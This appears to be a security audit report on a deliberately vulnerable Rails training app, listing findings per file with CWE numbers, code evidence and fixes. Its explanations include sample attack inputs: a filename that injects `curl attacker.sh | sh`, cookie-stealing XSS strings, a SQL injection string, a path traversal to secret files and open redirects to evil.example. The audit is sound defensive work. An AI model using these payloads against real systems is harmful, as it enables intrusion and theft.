
## Dockerfile

### [MEDIUM] Container runs as root (no USER directive)
- **File**: `Dockerfile:1-9`
- **CWE**: CWE-250
- **Evidence**:
```
FROM --platform=linux/amd64 ruby:3.4.1
RUN apt-get update -qq && apt-get install -y build-essential libpq-dev nodejs
RUN mkdir /myapp
WORKDIR /myapp
ADD Gemfile /myapp/Gemfile
ADD Gemfile.lock /myapp/Gemfile.lock
RUN gem install bundler
RUN bundle install
ADD . /myapp
```
- **Explanation**: The image never switches to a non-root user, so the application process runs as root inside the container. If the application is compromised (e.g., via an RCE bug in the Rails app), the attacker gains root privileges in the container, making container escape and host compromise easier. Add a dedicated user (`USER app`) after installing dependencies.

## app/controllers/admin_controller.rb

### [CRITICAL] Broken access control — admin authorization bypassed when `admin_id` is "1"
- **File**: `app/controllers/admin_controller.rb:3,75-77`
- **CWE**: CWE-863
- **Evidence**:
```ruby
before_action :administrative, if: :admin_param, except: [:get_user]
...
def admin_param
  params[:admin_id] != "1"
end
```
- **Explanation**: The `administrative` authorization check only runs when `params[:admin_id] != "1"`. Any unauthenticated/low-privileged attacker can perform privileged actions (e.g. `update_user`, `delete_user`, `dashboard`, `analytics`) simply by supplying `admin_id=1` in the request, completely bypassing the admin check. Impact: full account takeover (mass-assign any user's attributes), deletion of arbitrary users, and access to admin analytics.

### [CRITICAL] Mass assignment allows privilege escalation to admin
- **File**: `app/controllers/admin_controller.rb:39-45`
- **CWE**: CWE-915
- **Evidence**:
```ruby
user_params = params[:user].to_unsafe_h if params[:user].respond_to?(:to_unsafe_h)
user_params ||= params[:user]
filtered_params = user_params.reject { |k, v| (k == "password" || k == "password_confirmation") && v.blank? }
user.update(filtered_params)
```
- **Explanation**: Request parameters are passed directly to `update` with no strong-parameter permitting. An attacker (or a non-admin who exploited the bypass above) can POST `user[admin]=true` (or change another user's `email`, `password`, etc.) to escalate any account to administrator or hijack it.

### [HIGH] SQL injection via column/field names in analytics
- **File**: `app/controllers/admin_controller.rb:13,17,70-72`
- **CWE**: CWE-89
- **Evidence**:
```ruby
fields = custom_fields.join(",")
...
@analytics = Analytics.hits_by_ip(params[:ip], fields)
...
def custom_fields
  params.require(:field).keys
end
```
- **Explanation**: Arbitrary attacker-controlled hash keys from `params[:field]` are joined and interpolated into the SQL `SELECT` field list inside `Analytics.hits_by_ip`. A request like `?field[1 FROM analytics;--]=x` injects SQL into the query (e.g. exfiltrating data via UNION or stacked queries depending on the adapter). Requires admin access normally, but combined with the `admin_id=1` bypass it is exploitable by unauthenticated attackers.

### [MEDIUM] Unauthenticated access to user data via `get_user`
- **File**: `app/controllers/admin_controller.rb:3,27-31`
- **CWE**: CWE-306
- **Evidence**:
```ruby
before_action :administrative, if: :admin_param, except: [:get_user]
...
def get_user
  @user = User.find_by_id(params[:admin_id].to_s)
```
- **Explanation**: `get_user` is excluded from the `administrative` check entirely, so any unauthenticated user can enumerate user accounts by iterating `admin_id` values and retrieve user details (including whether the account is admin, via `@admin_select`) rendered in the view.

## app/controllers/api/v1/mobile_controller.rb

### [CRITICAL] Authentication bypass on all mobile API endpoints
- **File**: `app/controllers/api/v1/mobile_controller.rb:3`
- **CWE**: CWE-306
- **Evidence**:
```
skip_before_action :authenticated
```
- **Explanation**: The controller explicitly skips the `authenticated` before_action, so every action in this API controller is reachable by unauthenticated users. Combined with the data-exposure issue below, an attacker can query arbitrary records without any credentials. The `mobile_request?` check is not an authentication control — it only inspects the `User-Agent` header (or a session flag), which an attacker fully controls (e.g., `curl -A "ios"`), so it provides no real access restriction.

### [CRITICAL] Arbitrary class instantiation and unauthorized mass data exposure via user-controlled `params[:class]`
- **File**: `app/controllers/api/v1/mobile_controller.rb:10` (also line 17)
- **CWE**: CWE-917 (Expression Language Injection / unsafe constantization) & CWE-200
- **Evidence**:
```
model = params[:class].classify.constantize
respond_with model.find(params[:id]).to_json
...
model = params[:class].classify.constantize
respond_with model.all.to_json
```
- **Explanation**: The attacker-controlled `class` parameter is constantized, allowing instantiation of any constant in the application (e.g., `?class=user`, `?class=setting`, or non-AR classes). For any ActiveRecord model, `model.all.to_json` (line 18) dumps the entire table — including potentially sensitive fields not normally exposed (password digests, tokens, PII) — to unauthenticated callers (see auth bypass). `model.find(params[:id])` likewise exposes any record by ID. This is broken access control: no authorization check limits which models or records can be read. Impact: full unauthenticated disclosure of arbitrary database tables.

## app/controllers/application_controller.rb

### [HIGH] CSRF protection disabled
- **File**: `app/controllers/application_controller.rb:9`
- **CWE**: CWE-352
- **Evidence**:
```
#protect_from_forgery with: :exception
```
- **Explanation**: `protect_from_forgery` is commented out, so no CSRF token verification occurs on any state-changing request. An attacker can craft a cross-site page that submits forms (e.g., fund transfers, profile/email changes, admin actions) on behalf of an authenticated victim, since the app authenticates via cookies (`cookies[:auth_token]`) which are sent automatically.

### [HIGH] Authentication bypass via predictable/guessable auth token in cookie
- **File**: `app/controllers/application_controller.rb:20`
- **CWE**: CWE-287
- **Evidence**:
```
User.find_by(auth_token: cookies[:auth_token].to_s) ||
```
- **Explanation**: Session authentication relies on a persistent `auth_token` cookie with no expiry, rotation on password change, or invalidation logic shown. If tokens are predictable or leaked (e.g., via XSS, logs), they grant permanent account access independent of the session, and there is no mechanism to revoke them. Combined with disabled CSRF, cookie-based auto-authentication makes CSRF account-takeover trivial.

### [MEDIUM] Open redirect via user-controlled `url` parameter
- **File**: `app/controllers/application_controller.rb:26`
- **CWE**: CWE-601
- **Evidence**:
```
path = request.fullpath.present? ? root_url(url: request.fullpath) : root_url
redirect_to path and reset_session if !current_user
```
- **Explanation**: `request.fullpath` is attacker-controlled (the request path/query) and is passed as the `url` parameter to `root_url`, which becomes a redirect target after login. If the post-login handler redirects to `params[:url]` without validation, an attacker can lure victims to `https://app/login?url=https://evil.example` and redirect them to a phishing site after authentication (credential/token capture).

### [MEDIUM] Reflected/stored XSS via unsanitized CSS passthrough
- **File**: `app/controllers/application_controller.rb:58`
- **CWE**: CWE-79
- **Evidence**:
```
def sanitize_font(css)
  css
end
```
- **Explanation**: `sanitize_font` is exposed as a helper and returns its input completely unmodified — no sanitization at all. Any view using it to render user-supplied "font" CSS can inject `expression()`, `url(javascript:...)`, or HTML-breaking payloads, enabling XSS in victims' browsers.

### [LOW] Bare rescue suppresses authorization/data errors
- **File**: `app/controllers/application_controller.rb:47`
- **CWE**: CWE-703
- **Evidence**:
```
rescue
   redirect = true
end
```
- **Explanation**: The catch-all `rescue` swallows all exceptions (including `NoMethodError` from nil associations) during the access-control-adjacent `has_info` check. While it defaults to redirecting, masking errors here can hide failures in authorization logic and make related security checks silently degrade rather than fail loudly.

## app/controllers/benefit_forms_controller.rb

### [CRITICAL] Arbitrary class instantiation via `constantize` in download
- **File**: `app/controllers/benefit_forms_controller.rb:12`
- **CWE**: CWE-470 (Use of Externally-Controlled Input to Select Classes or Code, 'Unsafe Reflection')
- **Evidence**:
```ruby
file = params[:type].constantize.new(path)
```
- **Explanation**: An attacker fully controls `params[:type]`, which is constantized and instantiated with `params[:name]` as the constructor argument. Any class in the application (or loaded gems) can be instantiated with attacker-chosen arguments — e.g. instantiating classes whose constructors perform file/network operations, or classes like `File`/`IO`-wrapping objects. This can lead to arbitrary code execution depending on available classes, and at minimum is an unsafe reflection primitive.

### [HIGH] Path traversal / arbitrary file read via `send_file`
- **File**: `app/controllers/benefit_forms_controller.rb:11-13`
- **CWE**: CWE-22 (Improper Limitation of a Pathname to a Restricted Directory, 'Path Traversal')
- **Evidence**:
```ruby
path = params[:name]
file = params[:type].constantize.new(path)
send_file file, disposition: "attachment"
```
- **Explanation**: `params[:name]` is passed unsanitized to `send_file`. An attacker can supply `name=../../etc/passwd` (or `config/database.yml`, `config/master.key`, etc.) to download any file readable by the application process, including secrets and credentials. There is no whitelist or `File.basename` sanitization, and no check that the file resides in `public/data`.

### [MEDIUM] Uploaded files stored in publicly served directory
- **File**: `app/controllers/benefit_forms_controller.rb:70-71`
- **CWE**: CWE-552 (Files or Directories Accessible to External Parties)
- **Evidence**:
```ruby
data_path = Rails.root.join("public", "data")
```
- **Explanation**: User-uploaded benefit documents (potentially sensitive PII/medical/financial data) are saved under `public/`, which Rails/static servers serve directly to anyone. Combined with predictable filenames, unauthenticated users can retrieve other users' uploaded documents without any access control.

## app/controllers/password_resets_controller.rb

### [CRITICAL] Insecure deserialization of user-controlled input via Marshal
- **File**: `app/controllers/password_resets_controller.rb:6`
- **CWE**: CWE-502
- **Evidence**:
```
user = Marshal.load(Base64.decode64(params[:user])) unless params[:user].nil?
```
- **Explanation**: `Marshal.load` on attacker-supplied data allows arbitrary code execution via crafted gadget chains (e.g., RCE payloads known for Rails). An attacker simply POSTs a Base64-encoded malicious Marshal payload to `reset_password` and achieves remote code execution.

### [HIGH] Predictable password reset tokens (MD5 of email, no expiry)
- **File**: `app/controllers/password_resets_controller.rb:47-50`
- **CWE**: CWE-341
- **Evidence**:
```
hash = Digest::MD5.hexdigest(email)
"#{id}-#{hash}"
```
- **Explanation**: The reset token is just the user ID plus the unsalted MD5 of the email address — both guessable/known to anyone. An attacker can compute the token for any user and reset their password without access to their email. Tokens also never expire.

### [HIGH] Broken access control: password reset without token verification
- **File**: `app/controllers/password_resets_controller.rb:5-12`
- **CWE**: CWE-620
- **Evidence**:
```
def reset_password
  user = Marshal.load(Base64.decode64(params[:user])) unless params[:user].nil?
  ...
    user.password = params[:password]
    user.save!
```
- **Explanation**: `reset_password` never validates the reset token; the attacker fully controls the deserialized `user` object (including its `id`), so any user's password can be set directly by POSTing a serialized user object and matching passwords.

### [MEDIUM] Reflected XSS via `html_safe` on user input
- **File**: `app/controllers/password_resets_controller.rb:36`
- **CWE**: CWE-79
- **Evidence**:
```
flash[:error] = "There was an issue sending password reset email to #{params[:email]}".html_safe unless params[:email].nil?
```
- **Explanation**: `params[:email]` is interpolated and marked `html_safe`, bypassing Rails output escaping. A crafted link with a malicious `email` parameter executes attacker JavaScript in the victim's browser when the flash message renders.

### [LOW] User enumeration via differential responses
- **File**: `app/controllers/password_resets_controller.rb:32-37`
- **CWE**: CWE-204
- **Evidence**:
```
if @user && password_reset_mailer(@user)
  flash[:success] = "Password reset email sent to #{params[:email]}"
```
- **Explanation**: Distinct success/error messages reveal whether an email address is registered, enabling account enumeration.

## app/controllers/pay_controller.rb

### [HIGH] Broken access control — IDOR in destroy (no ownership check)
- **File**: `app/controllers/pay_controller.rb:28-35`
- **CWE**: CWE-639
- **Evidence**:
```
def destroy
  pay = Pay.find_by_id(params[:id])
  if pay.present? and pay.destroy
```
- **Explanation**: The record is looked up solely by `params[:id]` with no verification that it belongs to `current_user`. Any authenticated user can delete another user's direct-deposit record by iterating IDs (e.g., `DELETE /pay/123`). Financial data of other users can be destroyed, causing payroll deposits to fail.

### [HIGH] Decryption oracle exposing arbitrary encrypted values
- **File**: `app/controllers/pay_controller.rb:38-43`
- **CWE**: CWE-200
- **Evidence**:
```
def decrypted_bank_acct_num
  decrypted = Encryption.decrypt_sensitive_value(params[:value_to_decrypt])
  respond_to do |format|
    format.json { render json: {account_num: decrypted || "No Data" } }
  end
end
```
- **Explanation**: The endpoint decrypts any attacker-supplied ciphertext with no ownership verification or authorization check. Any authenticated user who obtains encrypted bank account values (e.g., from another user's `pay` record via IDOR or a data leak) can submit them here and receive the plaintext bank account number. This is a crypto/oracle misuse that defeats the purpose of encrypting sensitive values at rest.

### [MEDIUM] Sensitive bank data exposed in full via as_json
- **File**: `app/controllers/pay_controller.rb:22-26`
- **CWE**: CWE-200
- **Evidence**:
```
format.json { render json: {user: current_user.pay.as_json} }
```
- **Explanation**: `as_json` with no `only:`/`except:` serialization returns every column of the `Pay` record, including bank account/routing numbers (encrypted or plaintext depending on model), to the client. Over-exposure of sensitive financial data in API responses; combined with the decryption endpoint this leaks full account details.

### [LOW] Missing strong-parameter whitelisting (mass assignment surface)
- **File**: `app/controllers/pay_controller.rb:9-14`
- **CWE**: CWE-915
- **Evidence**:
```
pay = Pay.new(
  bank_account_num: params[:bank_account_num],
  bank_routing_num: params[:bank_routing_num],
  percent_of_deposit: params[:dd_percent],
  user_id: current_user.id
)
```
- **Explanation**: Raw `params` values are assigned directly without `require`/`permit` strong parameters. While `user_id` is set explicitly here, any additional writable model attributes (e.g., approval flags, amounts) could be injected via extra request parameters if the model or controller evolves, and no input validation/type coercion is applied to financial fields.

## app/controllers/sessions_controller.rb

### [HIGH] Open redirect via unvalidated `url` parameter
- **File**: `app/controllers/sessions_controller.rb:12` (and `:7`)
- **CWE**: CWE-601
- **Evidence**:
```
path = params[:url].present? ? params[:url] : home_dashboard_index_path
...
redirect_to path
```
- **Explanation**: The `url` parameter is taken directly from user input and passed to `redirect_to` after successful login without any validation that it is a local path. An attacker can craft a phishing link such as `https://app.example.com/login?url=https://evil.example.com/phish` (or `//evil.example.com`). Because the redirect only occurs after the user authenticates, victims are more likely to trust it, and the attacker captures users on a look-alike page after they've entered valid credentials. It can also be used to launder a malicious domain through the trusted application's domain. Fix by whitelisting/validating the destination, e.g. only allow paths starting with `/` and not `//`, or use `redirect_to path, only_path: true` / `URI.parse(path).host.nil?` checks.

## app/controllers/tutorials_controller.rb

### [HIGH] ReDoS via catastrophic backtracking in email validation
- **File**: `app/controllers/tutorials_controller.rb:23`
- **CWE**: CWE-1333
- **Evidence**:
```
email_pattern = /^([a-zA-Z0-9_\-\.]+)@((\[[0-9]{1,3}\.[0-9]{1,3}\.[0-9]{1,3}\.)|(([a-zA-Z0-9\-]+\.)+))([a-zA-Z]{2,4}|[0-9]{1,3})(\]?)$/
...
is_valid = email =~ email_pattern
```
- **Explanation**: An attacker sends a crafted `email` parameter (e.g., a long string of `a.` characters without a matching TLD) that triggers catastrophic backtracking in the nested-quantifier regex. Even with Rails 8's default `Regexp.timeout = 1`, each request burns a full second of CPU per worker, enabling trivial CPU exhaustion/DoS by flooding the unauthenticated endpoint with such requests.

### [HIGH] ReDoS via nested quantifiers in username validation
- **File**: `app/controllers/tutorials_controller.rb:57`
- **CWE**: CWE-1333
- **Evidence**:
```
username_pattern = /^(a+)+$/
...
is_valid = username =~ username_pattern
```
- **Explanation**: The canonical `(a+)+` pattern exhibits exponential backtracking on inputs like `"a" * 30 + "b"`. Since the endpoint is unauthenticated (see below), an attacker can send repeated requests that each consume the maximum regex timeout, exhausting worker threads/CPU and denying service to legitimate users.

### [MEDIUM] Authentication bypass on controller actions
- **File**: `app/controllers/tutorials_controller.rb:3-4`
- **CWE**: CWE-285
- **Evidence**:
```
skip_before_action :has_info
skip_before_action :authenticated
```
- **Explanation**: All actions in this controller, including the ReDoS-vulnerable validation endpoints, skip the `authenticated` before_action entirely. Any unauthenticated remote attacker can invoke `redos_email`, `redos_username`, etc., which combined with the ReDoS flaws above enables unauthenticated resource-exhaustion attacks. If these endpoints are intended only for logged-in tutorial users, the skip is an improper access-control exception.

### [LOW] Verbose error disclosure of exception messages
- **File**: `app/controllers/tutorials_controller.rb:188-189`
- **CWE**: CWE-209
- **Evidence**:
```
rescue => e
  render json: { error: e.message }, status: :internal_server_error
```
- **Explanation**: Raw exception messages are returned to the client, potentially leaking internal details (file paths, gem versions, SQL errors) that aid further attacks.

## app/controllers/users_controller.rb

### [CRITICAL] SQL Injection in user lookup
- **File**: `app/controllers/users_controller.rb:29`
- **CWE**: CWE-89
- **Evidence**:
```ruby
user = User.where("id = '#{params[:user][:id]}'")[0]
```
- **Explanation**: `params[:user][:id]` is interpolated directly into the SQL string. An attacker submits e.g. `id: "' OR 1=1 --"` (or via a crafted POST since `id` is attacker-controlled) to inject arbitrary SQL, allowing authentication bypass in the update flow, data exfiltration via UNION/error-based techniques, or blind boolean extraction of database contents.

### [HIGH] Broken access control — any user can update any account
- **File**: `app/controllers/users_controller.rb:29-36`
- **CWE**: CWE-639 / CWE-862
- **Evidence**:
```ruby
user = User.where("id = '#{params[:user][:id]}'")[0]

if user
  user.update(user_params_without_password)
```
- **Explanation**: The `update` action never verifies that the targeted user is `current_user`. Any authenticated user can POST another user's `id` and change that account's email, name, or password (lines 33-35), leading to full account takeover of arbitrary users.

### [HIGH] Mass assignment via `permit!`
- **File**: `app/controllers/users_controller.rb:49-51`
- **CWE**: CWE-915
- **Evidence**:
```ruby
def user_params
  params.require(:user).permit!
end
```
- **Explanation**: `permit!` whitelists all parameters, so in `create` an attacker can set protected attributes such as `admin: true` (or any other sensitive column) at signup, escalating to administrator privileges.

### [MEDIUM] Privilege escalation via `admin` attribute in update
- **File**: `app/controllers/users_controller.rb:55`
- **CWE**: CWE-915
- **Evidence**:
```ruby
params.require(:user).permit(:email, :admin, :first_name, :last_name)
```
- **Explanation**: The `admin` flag is permitted on update. Combined with the missing ownership check, any user can send `user[admin]=true` to grant themselves administrator privileges.

## app/controllers/work_info_controller.rb

### [HIGH] Insecure Direct Object Reference (IDOR) — missing authorization on user lookup
- **File**: `app/controllers/work_info_controller.rb:4`
- **CWE**: CWE-639
- **Evidence**:
```ruby
@user = User.find_by(id: params[:user_id])
if !(@user) || @user.admin
  flash[:error] = "Sorry, no user with that user id exists"
  redirect_to home_dashboard_index_path
end
```
- **Explanation**: The controller loads any user record based solely on the attacker-controlled `params[:user_id]` without verifying that the authenticated user is authorized to view that record (no `current_user` comparison or scoping). Any logged-in user can enumerate user IDs and view other users' work information, including admins' data (the check only blocks rendering for admin accounts, but non-admin victims' data is fully exposed). Impact: horizontal privilege escalation / sensitive information disclosure of all non-admin users.

## app/models/benefits.rb

### [HIGH] Path traversal via unsanitized uploaded filename
- **File**: `app/models/benefits.rb:6-8`
- **CWE**: CWE-22
- **Evidence**:
```
full_file_name = "#{data_path}/#{file.original_filename}"
f = File.open(full_file_name, "wb+")
f.write file.read
```
- **Explanation**: `file.original_filename` is client-controlled. A filename like `../../config/database.yml` (or `../../../app/...`) lets an attacker write arbitrary files anywhere the app user can write, e.g. overwriting application code or cron-controlled files, leading to remote code execution. Files are also written under `public/data`, so uploaded content is directly web-accessible.

### [CRITICAL] OS command injection in backup shell command
- **File**: `app/models/benefits.rb:15`
- **CWE**: CWE-78
- **Evidence**:
```
silence_streams(STDERR) { system("cp #{full_file_name} #{data_path}/bak#{Time.zone.now.to_i}_#{file.original_filename}") }
```
- **Explanation**: `file.original_filename` is interpolated unescaped into a shell command. A filename such as `x; curl attacker.sh | sh; #` results in `cp ... bak..._x; curl attacker.sh | sh; #`, executing arbitrary commands as the application user. Full server compromise. Use `FileUtils.cp` with sanitized filenames instead.

## app/models/user.rb

### [CRITICAL] Passwords hashed with unsalted MD5
- **File**: `app/models/user.rb:45,55`
- **CWE**: CWE-328
- **Evidence**:
```
if user.password == Digest::MD5.hexdigest(password)
...
self.password = Digest::MD5.hexdigest(self.password)
```
- **Explanation**: Unsalted MD5 is trivially crackable via rainbow tables/GPU brute force; any database leak exposes nearly all user passwords. Use bcrypt/argon2 with per-user salts.

### [HIGH] Authentication reveals whether email exists via distinct error messages
- **File**: `app/models/user.rb:44,48`
- **CWE**: CWE-204
- **Evidence**:
```
raise "#{email} doesn't exist!" if !(user)
...
raise "Incorrect Password!"
```
- **Explanation**: An attacker can enumerate registered email addresses by observing different error messages ("doesn't exist!" vs "Incorrect Password!"), aiding credential-stuffing and phishing.

### [MEDIUM] Auth token derived deterministically from user ID via weak encryption
- **File**: `app/models/user.rb:61`
- **CWE**: CWE-330
- **Evidence**:
```
self[column] = Encryption.encrypt_sensitive_value(self.id)
```
- **Explanation**: The auth token is an encryption of the sequential user ID rather than random data. If the encryption scheme is reversible/weak (or keys leak), tokens are predictable, allowing account takeover. Use `SecureRandom.hex` instead.

## app/models/work_info.rb

### [HIGH] Unauthenticated AES-CBC encryption of SSN (malleable ciphertext, no integrity)
- **File**: `app/models/work_info.rb:12-27`
- **CWE**: CWE-327
- **Evidence**:
```
aes = OpenSSL::Cipher.new(cipher_type)
aes.encrypt
aes.key = key[0..31]
aes.iv = iv if iv != nil
self.encrypted_ssn = aes.update(self.SSN) + aes.final
```
- **Explanation**: SSNs are encrypted with AES-256-CBC without any MAC/AEAD (no HMAC, no GCM). Anyone with write access to the database (SQLi, insider, compromised backup) can tamper with ciphertext blocks: CBC bit-flipping allows controlled modification of decrypted plaintext, and padding-oracle-style decryption is possible if the app surfaces `OpenSSL::Cipher` errors from `decrypt_ssn` (e.g., via `last_four`). Use AES-GCM or encrypt-then-MAC.

### [MEDIUM] Encryption of SSN disabled — sensitive data stored in plaintext
- **File**: `app/models/work_info.rb:5`
- **CWE**: CWE-312
- **Evidence**:
```
#before_save :encrypt_ssn
```
- **Explanation**: The callback that encrypts the SSN before saving is commented out, so `self.SSN` is persisted in plaintext in the database while `encrypted_ssn` remains unused. Any DB read access (SQL injection, leaked dump, logs) exposes full SSNs. Impact: mass PII/identity-theft exposure.

### [MEDIUM] Per-user IV stored retrievable alongside ciphertext with static global key
- **File**: `app/models/work_info.rb:29-37`
- **CWE**: CWE-329
- **Evidence**:
```
def key
  raise "Key Missing" unless KEY.present?
  KEY
end

def iv
  ...self.key_management.iv
end
```
- **Explanation**: A single global constant `KEY` is used for all records, and the IV is stored in the database (`key_management.iv`) next to the ciphertext it protects. An attacker who exfiltrates the database obtains both the IVs and (if `KEY` is hardcoded or in a committed config, as the constant implies) effectively everything needed to decrypt all SSNs. IVs should be random per encryption and the key held in a KMS/secrets manager, not a global constant in app code.

## app/views/layouts/shared/_header.html.erb

### [HIGH] Reflected/Stored XSS via `html_safe` on user-controlled data
- **File**: `app/views/layouts/shared/_header.html.erb:47`
- **CWE**: CWE-79
- **Evidence**:
```
<span class="text-dark"><%= current_user.first_name.html_safe %></span>
```
- **Explanation**: `first_name` is user-supplied data (set at signup or via account settings). Calling `html_safe` bypasses Rails' automatic ERB escaping, so a first name such as `<img src=x onerror=alert(document.cookie)>` is rendered as raw HTML in the header of every page the user visits. If an attacker can set another user's name (e.g., admin-managed accounts, shared registration flows), this becomes stored XSS executed in the victim's session, enabling cookie/session theft and actions under the victim's identity. Fix: remove `.html_safe` and rely on default escaping.

## app/views/sessions/new.html.erb

### [HIGH] DOM-based XSS via location.hash written with document.write
- **File**: `app/views/sessions/new.html.erb:89`
- **CWE**: CWE-79
- **Evidence**:
```
var paramValue = decodeURIComponent(hashParam.split('=')[1]);
// VULNERABLE: Directly writing user input to DOM
document.write("<div class='alert alert-info mt-3'>" + paramValue + "</div>");
```
- **Explanation**: The fragment (`#`) is never sent to the server, so no server-side escaping applies. An attacker crafts a link like `https://site/sessions/new#lang=<img src=x onerror=alert(document.cookie)>`; the browser decodes it and `document.write` injects it as raw HTML, executing attacker JavaScript in the page origin. This can steal sessions/credentials typed into the login form, or phish via DOM manipulation.

## config/initializers/constants.rb

### [HIGH] Hardcoded cryptographic secrets in source code
- **File**: `config/initializers/constants.rb:2-4`
- **CWE**: CWE-798 (Use of Hard-coded Credentials) / CWE-321 (Use of Hard-coded Cryptographic Key)
- **Evidence**:
```
ACCESS_TOKEN_SALT = "S4828341189aefiasd#ASDF"

RG_IV = "PPKLKAJDKGHALDJL482823458028"
```
- **Explanation**: The token salt and encryption IV are hardcoded in the repository. Anyone with source access (repo leak, ex-employee, public repo) can forge access tokens and decrypt/encrypt data using these values. Additionally, a static IV reused across encryptions breaks semantic security for any cipher mode relying on it (e.g., CBC). These values should be moved to environment variables/secret management and rotated.

## config/initializers/key.rb

### [LOW] Hardcoded cryptographic key in source code
- **File**: `config/initializers/key.rb:16`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```
else
  KEY = "123456789101112123456789101112123456789101112"
end
```
- **Explanation**: A secret key is hardcoded in the source and committed to the repository. Anyone with access to the codebase (including public/leaked repos) obtains the key, allowing them to forge signed tokens, decrypt data, or bypass integrity checks in any environment using this constant. Additionally, the production branch (line 13–14) defines no key at all, so production would raise `NameError` or fall back to insecure defaults depending on usage. The key should be supplied via environment variables or Rails encrypted credentials.

## config/initializers/session_store.rb

### [HIGH] Session cookie exposed to JavaScript (`httponly: false`)
- **File**: `config/initializers/session_store.rb:4`
- **CWE**: CWE-1004
- **Evidence**:
```
Railsgoat::Application.config.session_store :cookie_store, key: "_railsgoat_session", httponly: false
```
- **Explanation**: The session cookie is explicitly configured with `httponly: false`, making it readable by client-side JavaScript. Any XSS vulnerability in the application (or a compromised third-party script) allows an attacker to steal the session cookie via `document.cookie` and hijack the user's authenticated session. The session store is a cookie store, so the cookie contains the full session data signed with the app's secret — stealing it grants full account takeover. The `HttpOnly` flag should be enabled (and `secure: true` in production) to mitigate this.

## openshift-configs/Dockerfile

### [MEDIUM] Outdated EOL base image with known vulnerabilities
- **File**: `openshift-configs/Dockerfile:1`
- **CWE**: CWE-1104
- **Evidence**:
```
FROM ruby:2.6.5
```
- **Explanation**: Ruby 2.6.5 (and the Ruby 2.6 series entirely) reached end-of-life in March 2022. It is affected by multiple known CVEs (e.g., CVE-2021-41817, CVE-2021-31810, CVE-2022-28639 in Ruby's HTTP/URI/date parsing components). Running an EOL interpreter means these vulnerabilities will never receive patches, leaving the application exposed to known, exploitable parsing/DoS/RCE-class bugs. The image should be rebuilt on a supported Ruby version.
